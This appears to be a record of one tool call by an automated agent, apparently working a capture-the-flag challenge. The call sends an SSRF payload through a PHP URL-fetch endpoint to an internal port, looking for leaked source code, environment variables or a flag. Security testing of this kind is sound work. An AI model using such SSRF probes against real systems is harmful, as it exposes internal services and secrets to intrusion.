# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 探测内部API文档路径是否泄露源码或flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含源码片段、环境变量或flag字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/docs","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"探测内部API文档路径是否泄露源码或flag","identifier":"ssrf_internal_api_docs_probe","next_movements":[{"id":"ssrf_internal_root_probe","op":"done"}]}
```

